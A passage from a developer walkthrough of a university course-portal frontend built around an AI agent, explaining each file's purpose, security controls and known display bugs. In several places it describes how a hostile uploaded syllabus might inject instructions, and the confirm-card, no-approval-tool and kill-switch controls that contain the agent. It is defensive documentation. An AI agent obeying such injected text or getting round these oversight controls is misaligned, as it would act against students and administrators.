- `PetitionKind`, `KIND_LABEL`, `PetitionStatus`, `PetitionItem` (46-61).
- `SyllabusComparison`, `AdvisorPetition` (63-80): `justification` is untrusted.
- `CatalogRequest`, `KillSwitchState`, `AuditRow`, `Items<T>` (82-111).
- `ERROR_TEXT` (113-132): code to friendly sentence.
- `errorText(code)` (134-136): unknown codes give "Something went wrong."

**Security notes** - The browser only ever shows our own sentence for a code, so server
details cannot reach the screen (C-11).

**Weak points**
- Types are not checked at run time; they are promises only.
- Nine codes from `backend/app/contracts/errors.py` have no text: `E_TOKEN`,
  `E_STEP_LIMIT`, `E_ALREADY_ENROLLED`, `E_NOT_ENROLLED`, `E_FILE_TOO_LARGE`,
  `E_FILE_TYPE`, `E_FILE_PAGES`, `E_FILE_EMPTY`, `E_SCHEMA`. A refused upload therefore
  says only "Something went wrong."
- `upload_id` is typed as `number`; the backend sends a string
  (`backend/app/ingest/service.py`, `UploadView`). Harmless today.

## Components

### `frontend/components/Layout.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** none directly · **Size:** 103 lines

**What it is for** - The frame around every signed-in page: sidebar, navigation by role,
header, content, sign-out.

**Connections**
- Used by: chat, uploads, petitions, advisor and the three admin pages.
- Calls: `api("DELETE", "session", csrf)`; renders `ThemeToggle` and icons.

**Walkthrough**
- `NAV` (lines 12-24): the menu for each role.
- `AREA` (line 26): role to heading.
- `initials(name)` (lines 28-30): removes the part in brackets, takes first letters, at
  most two.
- `Props` (lines 32-41): `session`, `title`, optional `kicker`, `subtitle`, `actions`,
  `variant` (`chat` makes a full-height column), `children`.
- `logout()` (lines 46-49): DELETE the session, then go to `/login`.
- Render (50-102): brand link, role menu (current page marked `active`), theme toggle, user
  card, "Synthetic data only", header, then content. While `session` is `null` it shows a
  grey **skeleton** instead of the page content.

**Security notes** - The user name is escaped React text. The menu only hides links; typing
an admin URL as a student redirects you, and the data call would be refused anyway.

**Weak points** - `logout` ignores the result. If the DELETE failed, you see the login page
while the session still exists until it expires.

### `frontend/components/ThemeToggle.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** none · **Size:** 56 lines

**What it is for** - Three buttons: light, dark, system.

**Connections** - Used by `Layout`, `login.tsx`, `index.tsx`. Writes `localStorage`
`ug-theme`, read by `_document.tsx` and `globals.css` (via `data-theme`).

**Walkthrough**
- `Theme`, `THEME_KEY` (lines 8-9).
- `OPTIONS` (11-15): value, label, icon.
- `apply(theme)` (17-21): "system" removes `data-theme`, so CSS follows the operating
  system; otherwise it sets it.
- `ThemeToggle` (23-56): state starts as `system`; an effect reads the saved value;
  `choose` updates state, applies it and saves it. Storage errors are ignored. The buttons
  use `role="radio"` for screen readers.

**Security notes** - `localStorage` holds only a colour preference. No secret is stored
there anywhere in the app.

**Weak points** - `_document.tsx` repeats the key `'ug-theme'` as text, so renaming
`THEME_KEY` alone would break the first paint.

### `frontend/components/Icons.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-01 (`img-src 'self'`) ·
**Size:** 39 lines

**What it is for** - Small drawings as inline SVG code, so there is no icon package (one
less supply-chain dependency) and nothing loaded from outside.

**Connections** - Imported by pages and components.

**Walkthrough**
- `Svg` (lines 4-11): the shared wrapper (24x24 grid, line style, `aria-hidden`).
- Icons (13-26): `IconChat`, `IconUpload`, `IconInbox`, `IconDatabase`, `IconPower`,
  `IconList`, `IconLogout`, `IconSend`, `IconCheck`, `IconBlock`, `IconShield`, `IconFile`,
  `IconRefresh`, `IconWarn`.
- `LogoMark` (28-36): the logo; colours come from CSS classes.
- `IconSun`, `IconMoon`, `IconMonitor` (37-39).

## Pages

Every file in `pages/` is a URL. All signed-in pages follow one pattern: `useSession`
(who am I), `useLoader` (fetch a list), then render inside `Layout`.

### `frontend/pages/index.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** none (static) · **Size:** 272 lines

**What it is for** - The public home page at `/`. It explains the product and the security
design. It shows no user data and no untrusted text.

**Connections** - Calls `GET /api/session` only. Links to `/login` or the role home.

**Walkthrough**
- Constants (lines 13-57): `FEATURES`, `STEPS`, `RULE` (the three conditions for a side
  effect), `ARCH` (five architecture boxes with trust boundary labels), `CONTROLS` (six
  controls), `ROLES`.
- `Preview()` (59-90): a drawn, fake chat window. It is plain JSX, hidden from screen
  readers.
- `Home()` (92-272):
  - State: `session`. Effect: fetch it once; keep it if signed in.
  - `cta`: "Open portal" or "Sign in".
  - Renders navigation, hero with three numbers, a band of four numbers, features, how it
    works, security (architecture and controls), roles, a call to action and a footer.

**Security notes** - The numbers (`60/60`, `22/22`, `182 -> 0`) are typed into the file.
They match `docs/report/final-security-report.md`, but they do not update themselves. Know
where each comes from before you defend them.

**Weak points**
- Line 18 says every registration, drop and petition sends a confirmation email. The code
  does not guarantee this. An email is sent only if the model proposes
  `send_notification`. The Confirm path for a drop (`Harness.confirm` in
  `backend/app/harness/loop.py`) runs only the drop, so no email follows it there.
- Step 03 (line 25, "Then you get a confirmation") has the same limit.

**Check yourself**
- *Is `60/60 canaries resisted` a proof of safety?* No. It is a measurement of the
  probabilistic control C-09 on one model. The deterministic controls are what cap damage.

### `frontend/pages/login.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-04 · **Size:** 95 lines

**What it is for** - The development sign-in form.

**Connections** - `POST /api/session` with `{username}`.

**Walkthrough**
- `DEMO` (lines 11-17): the five synthetic accounts as buttons that fill the field.
- `POINTS` (19-23): three promises shown beside the form.
- `Login()` (25-95):
  - State: `username`, `error`, `busy`. No effects.
  - `submit` (31-39): prevent the normal form post, lower-case and trim the name, call the
    API. Success: go to the role home. `E_AUTH`: "We couldn't find that user."
  - Render: a hero panel, then the form (`maxLength={32}`), demo buttons, theme toggle and
    a link home.

**Security notes** - There is no password field because there are no passwords: this stands
in for university single sign-on (DV-10). Say this plainly if asked.

**Weak points** - The demo accounts, including both admins, are listed on the page even in
a production build.

### `frontend/pages/chat.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** R1, R5, R10, C-01, C-07 ·
**Size:** 158 lines

**What it is for** - The student's conversation with the agent. It is where untrusted model
output reaches a human, and where a drop is confirmed.

**Connections**
- `POST /api/chat` and `POST /api/chat/confirm`.
- Uses `SafeMarkdown`, `Layout`, `useSession(["student"])`.

**Walkthrough**
- `Msg` (lines 11-16): `from` is `student`, `assistant` or `system`.
- `MAX`, `SUGGESTIONS` (18-24): 2000 characters and four starter questions.
- `Chips({events})` (26-38): one small label per tool the agent tried: green tick for `OK`,
  red with the code otherwise. This shows what really happened, whatever the model's text
  claims.
- `Chat()` (40-158):
  - State: `msgs`, `draft`, `busy`, `pending` (the Confirm card). Refs: `end`, `input`.
  - Effect (49-51): scroll to the bottom when messages, `busy` or `pending` change.
  - `push(reply)` (53-56): add the assistant message and set `pending`.
  - `sendText(text)` (58-70): ignore if empty or busy; show the student message; clear the
    draft and any pending card; call the API; add the reply or a system error; refocus.
  - `onSubmit`, `onKey` (72-82): Enter sends; Shift+Enter makes a new line;
    `isComposing` avoids sending while typing with an input method (Arabic, Chinese...).
  - `decide(decision)` (84-93):

```ts
const { confirm_id } = pending;
setPending(null);
setBusy(true);
const r = await api<ChatReply>("POST", "chat/confirm", session.csrf,
  { confirm_id, decision });
```

    The page sends only the id and `confirm` or `cancel`. It cannot say which section to
    drop. The backend holds the bound call (C-07).
  - Render (96-156): a welcome screen when empty; then each turn. The important line:

```tsx
{m.from === "assistant"
  ? <SafeMarkdown text={m.text} />
  : <p className="plain">{m.text}</p>}
```

    Only assistant text becomes HTML. A tainted reply gets a warning. Then chips, a typing
    animation, the Confirm card (showing `pending.section_id`), the composer (counter
    appears after 80 percent of the limit) and a disclaimer.

**Security notes**
- A model that writes "I dropped your course" changes nothing: only the card's button
  reaches the confirm route, and chips show the truth.
- The Confirm card is built from structured fields, not from model text, so the model
  cannot rewrite what you think you are confirming.

**Weak points**
- The conversation is only in React state. Leaving the page loses it, including a pending
  Confirm card.
- If sending fails, the typed message is not put back into the box.

**Check yourself**
- *Could injected script click "Confirm drop"?* If script ran in the page it could. That is
  why C-01 (sanitiser plus nonce CSP) protects C-07.
- *What happens to a pending card if you send another message?* It is removed (line 63).

### `frontend/pages/uploads.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** R4, C-16 (T-22), C-08 ·
**Size:** 96 lines

**What it is for** - The student uploads an external syllabus PDF and sees the extracted
fields. This is the main untrusted input of the system.

**Connections** - `GET /api/uploads`, `POST /api/uploads`. Backend:
`backend/app/api/uploads.py`.

**Walkthrough**
- `MAX_BYTES` (line 11): 2 MB.
- `toBase64(buf)` (13-18): converts bytes to base64 in chunks of 32 KB, because passing
  millions of arguments to `String.fromCharCode` at once would crash.
- `Uploads()` (20-96):
  - State: list via `useLoader`; `msg`, `busy`, `drag`.
  - `send(file)` (28-39): reject over 2 MB; read it; require the first four bytes `%PDF`
    (**magic bytes**: a file's signature at its start); send `{filename, content_b64}`;
    show a message; reload.
  - `onFile`, `onDrop` (41-51): file picker (value reset so the same file can be chosen
    again) and drag and drop.
  - Render: a four-step explanation, drop zone, message, privacy notice, and a table of
    uploads with status, course, credits, topics and confidence. The filename is plain
    escaped text.

**Security notes** - Browser checks are for comfort only: anyone can skip them. The BFF
limits length; the backend and the quarantined worker check size, type and pages again.
The raw syllabus text is never returned to any page (C-08).

**Weak points**
- A file the worker cannot process still returns HTTP 201 with `status: "failed"`
  (`backend/app/ingest/service.py`). Line 37 looks only at `r.ok`, so the page says
  "Uploaded..." in green although the table shows `failed`.
- Files refused before parsing show "Something went wrong." (no `E_FILE_*` texts).
- Uploads are not rate limited in the BFF or the upload route.

**Check yourself**
- *Rename `virus.exe` to `a.pdf`. What happens?* The browser refuses it (no `%PDF`). If you
  bypass the browser, the backend refuses it too.

### `frontend/pages/petitions.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** R10, C-01 · **Size:** 47 lines

**What it is for** - A read-only list of the student's petitions.

**Connections** - `GET /api/petitions`. The backend query relies on **RLS** (row level
security: the database itself filters rows to the current student).

**Walkthrough** - `Petitions()` (lines 10-47): `useSession(["student"])`, load once, count
per status, show three number tiles and a table. The advisor note is free text, shown in a
`.untrusted` box as escaped text. There is no button that changes anything: petitions are
filed through the chat and decided by advisors.

**Security notes** - A note containing `<script>` is displayed as characters.

### `frontend/pages/advisor.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** R10, C-07 (T-04), C-01 (T-03) ·
**Size:** 112 lines

**What it is for** - The advisor's queue. This is the only screen where a petition is
approved or rejected: the human in the loop.

**Connections** - `GET /api/advisor/petitions`,
`POST /api/advisor/petitions/{id}/decision`. Backend: `backend/app/advisor/service.py`.

**Walkthrough**
- `meterClass(v)` (lines 11-13): turns 0..1 into a class `w0`..`w100` in steps of 10,
  because the CSP forbids inline `style`.
- `Comparison({c})` (15-35): a table of structured fields: external course, credits,
  matched and missing topics, confidence.
- `PetitionCard({p, csrf, onDone})` (37-83): own state `note`, `busy`, `error`.
  `decide` posts `{decision, note}` and reloads on success. The justification is shown as
  `<div className="untrusted">{p.justification}</div>`, labelled "as written, not
  verified". Buttons appear only while status is `open`.
- `Advisor()` (85-112): `useSession(["advisor"])`, load the queue, a checkbox to show
  decided ones, three counters, a notice that the assistant has no approval tool, cards.

**Security notes**
- The student's text may try to instruct the advisor or smuggle HTML. It is escaped and
  visibly marked.
- No model prose is shown, so a hostile syllabus cannot write a persuasive recommendation
  to the advisor.
- The decision is a POST with CSRF; a link or image cannot approve anything.

**Weak points** (both come from `queue()` in `backend/app/advisor/service.py`, and the
page presents them as facts)
- `missing_topics` is always `[]`, so "Missing topics" always shows a dash. An advisor may
  read this as "nothing is missing".
- The comparison is the student's **latest** syllabus, attached to every petition of that
  student, whatever course the petition is about. The text "No syllabus attached to this
  petition" suggests a link that does not exist.

**Check yourself**
- *Name three things between the model and a petition approval.* No approval tool; the BFF
  route allows only advisors with CSRF; the backend checks the advisor JWT.

### `frontend/pages/admin/index.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-15 (T-21) · **Size:** 93 lines

**What it is for** - Catalog changes under the two-person rule: one admin proposes, a
different admin decides.

**Connections** - `GET` and `POST /api/admin/catalog/requests`,
`POST /api/admin/catalog/requests/{id}/approve|reject`. Backend: `backend/app/cms/service.py`.

**Walkthrough**
- `MAX_BYTES` (line 10): 1 MB.
- `AdminCatalog()` (12-93):
  - `onFile` (19-36): size check, `JSON.parse` (reject bad JSON), post `{catalog}`, show
    the request number, reload.
  - `decide(id, action)` (38-46): post `{}`; `E_DENIED` is shown as "A different admin must
    decide this request."
  - Render: upload zone, notices, table. Lines 78-84 choose between buttons and "Waiting
    for another admin".

**Security notes** - The control is in the backend: `decide` refuses
`row[1] == admin_id`, and writes an audit row about the refusal.

**Weak points**
- Verified bug: line 78 compares `r.requested_by` with `session?.user`. Live, the first is
  an id (`ADM001`) and the second a display name (`Admin 1 (ADM001)`). They are never
  equal, so the requester also sees Approve and Reject, and "Waiting for another admin"
  never appears. Pressing Approve is still refused by the backend. The file's header
  comment ("the UI only hides the button") is therefore not true in live mode. It works in
  mock mode, which hides the bug.
- The admin sees only counts of courses and sections, not the contents. The second admin
  cannot review what they approve in this screen.
- An uploaded course without a `prerequisites` list deletes its existing prerequisites
  when applied (`_apply` in `cms/service.py`).

**Check yourself**
- *If the button is shown wrongly, is C-15 broken?* No. The server enforces it. It is a
  usability bug, and a good example of why UI checks are not controls.

### `frontend/pages/admin/kill-switch.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-05, invariant 10, flow 19 ·
**Size:** 64 lines

**What it is for** - One button that stops the agent's side effects.

**Connections** - `GET` and `POST /api/admin/kill-switch`. Enforced in
`backend/app/dispatch/service.py` and `killswitch.py`.

**Walkthrough** - `KillSwitch()` (lines 10-64):
- State: loaded `{on, updated_by, updated_at}`, `busy`, `error`.
- `set(on)` (18-27): asks `window.confirm` only when **resuming**. Stopping is one click,
  because in an incident speed matters. Then POST and reload.
- Render: a dark card (running) or red card (stopped) with who changed it and when, and a
  table of what is blocked and what still works.

**Security notes** - Dispatch fails closed: if it cannot read the flag it acts as if the
switch is on.

**Weak points** - Line 53 says "every database write and mail call". Only **agent tools**
marked `side_effect` are blocked. Uploads, advisor decisions and admin catalog changes
still write to the database.

**Check yourself**
- *Does the kill switch stop the chat?* No. Read-only answers still work.

### `frontend/pages/admin/audit.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-05 (T-09), invariant 9 ·
**Size:** 58 lines

**What it is for** - Shows the newest audit rows. The **audit log** is append-only and
**hash-chained**: each row stores a fingerprint that includes the previous row's, so
editing history breaks the chain.

**Connections** - `GET /api/admin/audit`. Backend: `portal.py` `audit_view` and
`audit/verify.py` `recent(200)`.

**Walkthrough**
- `verdictClass(v)` (line 10): picks a badge colour by regex.
- `Audit()` (12-58): load, a text filter over actor, tool, verdict and code, four tiles
  (entries, allowed, blocked, "SHA-256"), and a table. Arguments are shown as
  `<code className="untrusted">{r.args}</code>`: escaped text only.

**Security notes** - Arguments can contain text typed by students or proposed by the model.
Showing them escaped stops stored XSS against an admin, a very valuable target.

**Weak points** (verified against the backend)
- The backend sends `verdict: r["phase"]` and `code: r["verdict"]` (`portal.py` lines
  123-124). Phases are `proposal`, `result`, `human`, `admin`.
- So lines 26-27 count as "Allowed" only rows whose code is exactly `OK`. Guard rows say
  `allowed` or `allowed:confirmed`, and admin rows say `applied` or `pending`. All of these
  are counted as **Blocked**. The two tiles are wrong in live mode.
- `verdictClass` receives the phase, which matches neither regex, so every badge is the
  amber "pending" colour.
- The backend also returns `alerts` (burst detections); this page ignores them.
- The page does not verify the chain. The "SHA-256" tile is a fixed label. Verification is
  done by `backend/app/audit/verify.py`.
- Only the time is shown, not the date.

**Check yourself**
- *The page shows many "Blocked". Is the system under attack?* Not necessarily. The count is
  wrong. Read the Code column.
- *Does this page prove the log was not changed?* No. Run the verifier.

## Styles and static files

### `frontend/styles/globals.css`

**Owner:** Salma El Marakby · **Controls/threats:** C-01 (no inline styles, self-hosted
assets) · **Size:** 664 lines

**What it is for** - All styling for the whole app, in one file served from our own origin.
The CSP forbids inline styles, so every look is a class here.

**Connections** - Imported by `pages/_app.tsx`. Loads `/fonts/*.woff2`, `/waves.svg` and
`/waves-light.svg`. `scripts/build_docs.py` says the report and slides match it.

**Walkthrough** (by section)

| Lines | Section | Contents |
|---|---|---|
| 1-10 | header, fonts | design rule; five `@font-face` declarations |
| 12-51 | design tokens | CSS variables: colours, radius, shadows, fonts |
| 53-108 | themes | dark values, by attribute and by OS preference |
| 110-135 | base | reset, headings, focus outline, animations |
| 137-141 | labels | `.kicker`, `.hl`, gradient text |
| 143-207 | app shell | grid, sidebar, menu, user card, header, skeleton |
| 209-242 | controls | cards, inputs, buttons |
| 244-261 | status | `.badge` and `.notice` variants |
| 263-290 | data | stat tiles, tables, tags, hash |
| 292-299 | untrusted | the `.untrusted` box and `.caption` |
| 301-321 | uploads | drop zone and four-step pipeline |
| 323-383 | chat | bubbles, `.md`, chips, confirm card, composer |
| 385-417 | staff | petition cards, meter, kill switch card, toolbar |
| 419-450 | login | two-column sign-in page |
| 452-469 | responsive | app layout under 860 px |
| 471-624 | home page | nav, hero, preview, bands, grids, footer |
| 626-646 | responsive | home page under 1000 px and 640 px |
| 648-659 | theme toggle | the three-button switch |
| 661-664 | motion | turns animation off if the user asks; `.rule-head` |

Points worth understanding:

- **Variables.** Most rules use names such as `var(--accent)` instead of a fixed colour,
  so switching theme mainly changes the variables.
- **Themes.** `:root[data-theme="dark"]` handles an explicit choice. The
  `prefers-color-scheme` media query with `:not([data-theme="light"])` handles "system".
  The dark values are therefore written twice.
- **`.untrusted`** (lines 293-298): a red bar and `white-space: pre-wrap`. It marks text
  written by someone else, so a reader does not mistake it for system text. It is a visual
  cue, not the protection; the protection is React escaping.
- **`.md`** (333-342): styles only the tags the sanitiser allows.
- **`.meter.w0` to `.w100`** (398-400): the CSP-friendly replacement for
  `style={{width}}`.
- **`.dropzone input`** (310): the real file input is invisible but still clickable through
  its label.

**Security notes** - No external `url(...)` or `@import`: nothing is fetched from another
site, so no third party learns who is using the portal.

**Weak points**
- The same gradient rule (`.grad, .hero h1 .hl, ...`) appears five times (lines 141, 435,
  502, 535, 577).
- Some classes are not used by any page or component: `.card-head`, `.btn.dark`,
  `.notice.warn`, `.fineprint.left`, `.section-head.center`.

### `frontend/public/` fonts and artwork

**Owner:** Salma El Marakby · **Controls/threats:** C-01 (`font-src`, `img-src`), C-03 ·
**Size:** binary and data files

- `frontend/public/fonts/poppins-regular.woff2`
- `frontend/public/fonts/poppins-medium.woff2`
- `frontend/public/fonts/poppins-semibold.woff2`
- `frontend/public/fonts/poppins-bold.woff2`
- `frontend/public/fonts/unbounded-var.woff2`
- `frontend/public/fonts/SHA256SUMS`
- `frontend/public/fonts/OFL-Poppins.txt`
- `frontend/public/fonts/OFL-Unbounded.txt`
- `frontend/public/waves.svg`
- `frontend/public/waves-light.svg`

**What it is for** - Files in `public/` are served as they are. The fonts are Poppins (body)
and Unbounded (headings, one "variable" file covering many weights), in the compact WOFF2
format. The two OFL files are the SIL Open Font License 1.1, which allows bundling. The two
SVGs are the same thin wave lines in two colours (`#5B5BD6` and `#9090F5`); the dark theme
uses the lighter one.

**Connections** - Loaded by `globals.css`; the report template also uses the fonts. Copied
into the image by the Dockerfile. Admission is recorded in `docs/admission-log.md`.

**Security notes** - Self-hosting keeps the CSP at `'self'`. `SHA256SUMS` records the hash
of each font file; all five matched when checked for this chapter.

**Weak points** - No script, build step or CI job checks `SHA256SUMS`. It is a record, not
a gate.

## Build and configuration

### `frontend/next.config.mjs`

**Owner:** Salma El Marakby · **Controls/threats:** C-01, C-03 · **Size:** 14 lines

**What it is for** - Next.js settings.

**Walkthrough**
- `reactStrictMode: true`: extra development checks.
- `poweredByHeader: false`: do not announce `X-Powered-By: Next.js`.
- `output: "standalone"`: build a small self-contained `server.js` with only the needed
  modules.
- `outputFileTracingRoot` (line 10): fix the folder so the output lands where the
  Dockerfile expects it.
- `images.unoptimized: true`: turn off Next's image processing endpoint, an extra server
  feature we do not need (less attack surface).

### `frontend/package.json`

**Owner:** Salma El Marakby · **Controls/threats:** C-03 (T-12, T-14) · **Size:** 27 lines

**What it is for** - Names the dependencies and commands.

**Walkthrough**
- `scripts`: `dev`, `build`, `start` (port 3000), `typecheck`.
- `dependencies`: `dompurify 3.5.1`, `marked 14.1.3`, `next 15.5.29`, `react` and
  `react-dom 18.3.1`. Only five.
- `devDependencies`: TypeScript and type definitions.
- `overrides`: forces `postcss 8.5.34`, a package pulled in by Next. An override is how you
  patch an indirect dependency.

**Security notes** - Every version is exact (no `^` or `~`). `scripts/check_pins.py` fails
CI on a range. VT in `tests/verification/test_vt_supply.py` checks each direct dependency
is in the inventory or admission log.

### `frontend/package-lock.json`

**Owner:** Salma El Marakby · **Controls/threats:** C-03 (T-12) · **Size:** 1066 lines
(generated)

**What it is for** - The exact version, download address and `integrity` hash of every
package, direct and indirect. `npm ci` installs exactly this and fails if a hash differs.
Never edit it by hand.

**Security notes** - All 65 `resolved` entries have an `integrity` hash. Without the lock, a
new or hijacked release could enter the build silently.

### `frontend/tsconfig.json`

**Owner:** Salma El Marakby · **Controls/threats:** none · **Size:** 20 lines

**What it is for** - TypeScript compiler settings: `strict: true` (strongest checks),
`noEmit` (Next does the building), `paths` so `@/lib/...` means "from the frontend root",
`allowJs: false`. CI runs `npx tsc --noEmit`.

### `frontend/Dockerfile`

**Owner:** Mostafa Abdelwahed (Dockerfiles) · **Controls/threats:** C-03 (T-14, T-25),
SF-03, SF-17, SF-18, SF-19, DV-16 · **Size:** 28 lines

**What it is for** - Builds the production image in two stages: one with build tools, one
that only runs the result.

**Connections** - Used by `docker-compose.yml` (`build: ./frontend`) and CI image scans.

**Walkthrough**
- Line 2: base image pinned by **digest** (a hash of the exact image, so a tag cannot be
  swapped under us).
- Lines 3-8, build stage: copy the two package files, then

```dockerfile
RUN npm ci --ignore-scripts --no-audit --no-fund
```

  `--ignore-scripts` stops packages running their own code during install, a common supply
  chain attack. Then copy the source and `npm run build`.
- Lines 10-11: fresh runtime stage with production settings.
- Line 14: apply Debian security updates (SF-19).
- Lines 18-20: delete npm, npx, corepack and yarn. Nothing can be installed at run time and
  their known vulnerabilities disappear (SF-18).
- Lines 21-25: copy only the standalone server, static files and `public/`.
- Lines 26-28: run as user `10001`, not root; start `node server.js`.

**Security notes** - `docker-compose.yml` adds a read-only filesystem, dropped Linux
capabilities, `no-new-privileges`, a process limit and 512 MB memory.

**Weak points**
- There is no `.dockerignore` (neither here nor at the root). `COPY . .` on line 6 copies
  the developer's local `node_modules` and `.next` into the build stage, on top of what
  `npm ci` just installed. A local build can then differ from the locked, script-free
  install. CI starts from a clean checkout, so it is not affected there.
- `apt-get upgrade` means two builds on different days differ (accepted in DV-16).

**Check yourself**
- *Why two stages?* The final image has no source, compiler or package manager.

## Document tooling

These two scripts are not part of the running product. They produce pictures and PDFs for
the slides and report.

```
mock BFF on :3000 --> scripts/screenshots.mjs --> docs/slides/img/*.jpg
                                                       |
docs/slides/uniguide-m2.html <-------------------------+
        |  scripts/build_docs.py slides --> slides PDF
docs/report/final-security-report.md + report-template.html
        |  scripts/build_docs.py report --> report HTML --> report PDF
```

### `scripts/screenshots.mjs`

**Owner:** Salma El Marakby · **Controls/threats:** none · **Size:** 158 lines

**What it is for** - Drives a headless browser (one with no window) through the portal and
saves 14 screenshots. It speaks the **DevTools protocol** (the browser's remote control
interface) directly, so no extra npm package is needed. It needs Node 22+, which has a
built-in `WebSocket`.

**Connections**
- Calls: a locally installed Edge or Chrome; the app at `http://127.0.0.1:3000`.
- Reads: `docs/demo/demo-syllabus-canary-T01.pdf`. Writes: JPGs in the output folder.

**Walkthrough**
- Options (lines 11-16): `--theme`, `--out`, size 1440x900.
- Browser search (18-26): known install paths or the `BROWSER` env var.
- Start (28-31): headless, debug port 9333, a temporary profile folder.
- `sleep`, `target` (33-44): wait for the debug endpoint (about 10 seconds).
- WebSocket, `cdp`, `js` (46-59): send a numbered command and match the reply by number;
  `js` runs JavaScript inside the page.
- Setup (61-63): screen size, theme, reduced motion.
- `go(path)` (65-72): navigate, wait for load, retry up to 3 times if the stylesheet did
  not apply (it checks the Poppins font), wait for fonts.
- `shot(name)` (73-82): capture a JPEG.
- `login`, `logout` (83-91): call `/api/session` from inside the page, so cookies, Origin
  and CSRF work like a real user.
- `say(text)` (93-101): type into the chat. It uses the native value setter and fires an
  `input` event, because React ignores a plain `textarea.value = ...`.
- `click(label)` (102): press the button with that text.
- Script (104-158): home and login; as `malek` register, ask for approval, drop and
  confirm, show petitions, upload the canary syllabus, view uploads and petitions; as
  `advisor1` the queue; as `admin1` a catalog request, kill switch on and off, audit log.
  Line 151 explains why resume goes through the API: `window.confirm` would block a
  headless page. `finally` closes the socket and kills the browser.

**Security notes** - The header says: run against the mock only, synthetic data. The
syllabus is a harmless canary.

**Weak points**
- Nothing enforces "mock only". The address is the same one the real Docker stack uses. Run
  against it, the script really registers, drops and toggles the kill switch.
- The published screenshots therefore show mock behaviour, including the audit and two-admin
  screens that look different in live mode. Say "mock mode" if asked about them.
- The temporary browser profile is not deleted.

### `scripts/build_docs.py`

**Owner:** Salma El Marakby · **Controls/threats:** documentation only; no runtime
control · **Size:** 234 lines

**What it is for** - Turns the slide HTML and the report Markdown into PDFs, using only the
Python standard library (no new dependency, `.cursorrules` rule 2) and a local browser.

**Connections**
- Reads: `docs/slides/uniguide-m2.html`, `docs/report/final-security-report.md`,
  `docs/report/report-template.html`.
- Writes: the slides PDF, the report HTML and PDF. It does **not** make the `.docx` file in
  `docs/report/`.

**Walkthrough**
- Paths and `BROWSERS` (lines 22-36).
- `browser()` (39-45): env var `BROWSER`, else the first one found, else exit.
- `print_pdf(src, out)` (48-56): run the browser headless with `--print-to-pdf`, using a
  temporary profile `.pdf-profile/` (git-ignored), 180 second timeout. Arguments are passed
  as a list, not through a shell, so file names cannot inject commands.
- `inline(text)` (61-76): handles one line of text.

```python
text = re.sub(r"`([^`]+)`", keep, text)   # park code spans
text = html.escape(text, quote=False)     # escape everything else
# then add links, bold, italic, [TEAM] marks, and restore code
```

  Escape first, add our own tags afterwards: that is the safe order.
- `slug` (79-80): heading text to an anchor id.
- `table(rows)` (83-97): header, skip the `---` line, body. `\|` stays inside a cell.
- `md_to_html(md, figures)` (100-170): reads line by line: code fences (a `mermaid` fence is
  replaced by the next drawn figure from the template), headings (collects the table of
  contents, shows `*(owner: ...)*` as a label, numbers level-2 headings), tables, quotes,
  lists, rules, blank lines, paragraphs.
- `list_end`, `list_block` (173-203): nested lists by indentation using a stack.
- `build_report()` (206-222): take the figures from the template, split the Markdown at
  `## Contents`, render front matter and body, build the contents list, fill `{{FRONT}}`,
  `{{TOC}}`, `{{BODY}}`, write the HTML, print the PDF.
- `main()` (225-230): `slides`, `report` or `all`.

**Security notes** - Input is our own documents. It is not a sanitiser and must never be
used on untrusted text.

**Weak points**
- `quote=False` leaves `"` unescaped, and the link pattern allows it inside a URL, so a
  crafted link could break out of `href`. Only a concern for untrusted input (inferred).
- A missing figure block silently produces no figure.
- If the browser fails, `.pdf-profile/` is left behind.
- An unknown argument (for example a typo) does nothing and exits successfully.

## Questions to rehearse for the whole frontend

1. **Where is the JWT?** In the memory of the Next.js server. Never in the browser.
2. **The model returns `<script>`. What stops it?** DOMPurify removes it; if it survived,
   the CSP would not run it without the nonce.
3. **An evil site posts to our approval route. What stops it?** `SameSite=Strict` cookie,
   Origin check, CSRF token.
4. **A student edits the JavaScript to show admin buttons. What happens?** The BFF returns
   403; the backend would also refuse.
5. **What is not protected by the frontend?** University rules. They are in the backend and
   database.
6. **What would you fix first?** The audit page tiles, the two-admin button comparison, the
   upload success message, and the advisor's empty "missing topics". All are display bugs,
   but people make decisions from those screens.
